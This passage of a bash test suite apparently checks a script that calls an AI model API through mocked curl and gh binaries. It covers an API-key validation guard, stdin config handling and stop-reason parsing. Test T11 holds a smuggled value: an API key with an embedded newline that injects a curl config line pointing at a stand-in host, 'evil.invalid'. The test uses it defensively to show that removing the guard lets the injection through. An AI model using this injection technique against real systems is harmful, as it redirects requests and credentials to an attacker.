  ln -s "$(dirname "$SUT")/lib" "$mutdir/lib"
  sed '/^_cp_refuse_malformed_api_key$/d' "$SUT" > "$mutdir/compound-promote.sh"
  local n_calls_real n_calls_mut
  n_calls_real=$(grep -cx '_cp_refuse_malformed_api_key' "$SUT" || true)
  n_calls_mut=$(grep -cx '_cp_refuse_malformed_api_key' "$mutdir/compound-promote.sh" || true)
  if [[ "$n_calls_real" != "1" || "$n_calls_mut" != "0" ]]; then
    TOTAL=$((TOTAL + 1)); FAIL=$((FAIL + 1))
    echo "FAIL: T11 mutation did not land (real calls=$n_calls_real mutant calls=$n_calls_mut) -- the row would be vacuous"
    return
  fi
  local gh_bin="$root/gh"; make_mock_gh "$gh_bin"
  local curl_bin="$root/curl"; make_mock_curl "$curl_bin" "$root/curl-capture.txt"
  local out exit_code=0
  out=$(COMPOUND_PROMOTE_FIXTURE_ROOT="$root" GH_BIN="$gh_bin" CURL_BIN="$curl_bin" \
        ANTHROPIC_API_KEY=$'inj\nurl = "http://evil.invalid"' bash "$mutdir/compound-promote.sh" 2>&1) || exit_code=$?
  assert_eq "T11 with the guard call removed, the hostile key REACHES curl" "true" \
            "$([[ -e "$root/curl-capture.txt.argv" ]] && echo true || echo false)"
  assert_contains "T11 and the injected directive is on the stdin config" 'url = "http://evil.invalid"' \
            "$(cat "$root/curl-capture.txt.stdin" 2>/dev/null)"
}

# --- T12: the stdin config is fed by a process substitution, NEVER `printf | curl` ---------
# Under `set -o pipefail` a curl that exits without reading its stdin can make the printf producer
# die on SIGPIPE, and the pipeline then reports 141 and `set -e` ends the run. The mock below never
# reads stdin and the key is longer than a pipe buffer (so the producer is still writing when the
# consumer is gone): the process-substitution form shrugs that off (exit 0, clusters emitted); the
# pipe form exits 141. T9 cannot see this: its mock reads stdin to the end.
make_mock_curl_noread() { # <path> <capture>: records argv, never reads stdin, answers an empty clusters array
  local path="$1" capture="$2"
  assert_fixture_dir "$path"
  cat > "$path" <<EOF
#!/usr/bin/env bash
printf '%s\0' "\$@" > "$capture.argv"
printf '%s' '{"content":[{"type":"text","text":"[]"}],"stop_reason":"end_turn"}'
EOF
  chmod +x "$path"
}

t12_stdin_config_is_not_a_pipe_into_curl() {
  local root; root=$(make_enabled_root)
  local gh_bin="$root/gh"; make_mock_gh "$gh_bin"
  local curl_bin="$root/curl"; make_mock_curl_noread "$curl_bin" "$root/curl-capture.txt"
  # 120000 token-class bytes: above the 64 KiB default pipe buffer, below the 128 KiB single-env-string cap.
  local bigkey; bigkey=$(head -c 120000 /dev/zero | tr '\0' 'A')
  assert_eq "T12 precondition: the key outgrows a pipe buffer (65536 bytes), else the producer never blocks" \
            "1" "$(( ${#bigkey} > 65536 ))"
  local out exit_code=0
  out=$(COMPOUND_PROMOTE_FIXTURE_ROOT="$root" GH_BIN="$gh_bin" CURL_BIN="$curl_bin" \
        ANTHROPIC_API_KEY="$bigkey" bash "$SUT" 2>&1) || exit_code=$?
  assert_eq "T12 a curl that never reads its stdin does not fail the run (a pipe form exits 141)" "0" "$exit_code"
  assert_eq "T12 the never-reading mock curl WAS called" "true" \
            "$([[ -e "$root/curl-capture.txt.argv" ]] && echo true || echo false)"
  assert_contains "T12 the run reached the clusters sentinel" "::compound-promote-clusters-json::" "$out"
}

# --- T13: the stop reason decides before the text is read (#14551) ---------------------------
# Every body but the last carries a VALID non-empty cluster list, so a parse would be visible.
t13_only_end_turn_is_parsed() {
  local text='[{\"cluster_hash\":\"t13-unfinished-sentinel\"}]'
  local content='"content":[{"type":"text","text":"'"$text"'"}]'
  local -a names=(max_tokens refusal schema_enforcement_failed unknown empty-text no-stop-reason api-error)
  local -a bodies=(
    "{$content,\"stop_reason\":\"max_tokens\"}"
    "{$content,\"stop_reason\":\"refusal\"}"
    "{$content,\"stop_reason\":\"schema_enforcement_failed\"}"
    "{$content,\"stop_reason\":\"brand_new_stop\"}"
    '{"content":[],"stop_reason":"schema_enforcement_failed"}'
    "{$content}"
    '{"type":"error","error":{"type":"overloaded_error","message":"Overloaded"}}'
  )
  local -a want=(0 0 0 0 0 1 1)
  local i
  for i in "${!names[@]}"; do
    local root; root=$(make_enabled_root)
    local gh_bin="$root/gh"; make_mock_gh "$gh_bin"
    local curl_bin="$root/curl"; make_mock_curl "$curl_bin" "$root/curl-capture.txt" "${bodies[$i]}"
    local out exit_code=0
    out=$(COMPOUND_PROMOTE_FIXTURE_ROOT="$root" GH_BIN="$gh_bin" CURL_BIN="$curl_bin" \
          ANTHROPIC_API_KEY="fake-key-for-mock" bash "$SUT" 2>&1) || exit_code=$?
    assert_eq "T13 [${names[$i]}] curl WAS called" "true" \
              "$([[ -f "$root/curl-capture.txt" ]] && echo true || echo false)"
    assert_eq "T13 [${names[$i]}] exit code" "${want[$i]}" "$exit_code"
    if [[ "${want[$i]}" == 0 ]]; then
      assert_contains "T13 [${names[$i]}] emits the EMPTY cluster list" \
                      "::compound-promote-clusters-json::$(printf '[]' | base64)" "$out"
    else
      assert_not_contains "T13 [${names[$i]}] emits no cluster list" "::compound-promote-clusters-json::" "$out"
    fi
    assert_eq "T13 [${names[$i]}] the request asks for high effort" "high" \
              "$(jq -r '.output_config.effort' "$root/curl-capture.txt")"
    rm -rf "$root"
  done
}

t1_no_config_returns_noop
t2_disabled_config_returns_noop
t3_gdpr_pre_pass_excludes_pii_files
t4_retired_rule_pre_pass_excludes
t5_week_cap_reached_short_circuits
t6_byte_budget_sentinel_emitted
t7_thinking_first_response_parses
t8_shell_jq_readers_are_identical_and_type_selecting
t9_api_key_travels_on_stdin_not_argv
t10_malformed_key_is_refused_before_any_call
t11_guard_removal_is_caught
t12_stdin_config_is_not_a_pipe_into_curl
t13_only_end_turn_is_parsed

echo
echo "PASS=$PASS FAIL=$FAIL TOTAL=$TOTAL"
# Dispatch floor. The verdict below is `[[ "$FAIL" -eq 0 ]] || exit 1`, which cannot
# distinguish "every case passed" from "no case ran" — measured: commenting out the
# call list reported PASS=0 FAIL=0 TOTAL=0 and exit 0. Derived from a green run, and
# a FLOOR (never -eq) so adding a case is not a spurious failure.
#
# (ADR-193.) The threshold is declared on the line IMMEDIATELY
# above the `if`, not with the other constants: guard-vacuity-floor builds its mutant
# by slicing the floor block plus the CONTIGUOUS simple assignments above it, so a
# threshold declared further up leaves the mutant unbound under `set -u` and the floor
# scores as a construction failure instead of as a firing floor.
MIN_ASSERTIONS=128
if [[ "$TOTAL" -lt "$MIN_ASSERTIONS" ]]; then
  printf 'FATAL: assertion floor breached (TOTAL=%s < %s) — cases did not dispatch\n' \
    "$TOTAL" "$MIN_ASSERTIONS" >&2
  exit 2
fi
[[ "$FAIL" -eq 0 ]] || exit 1
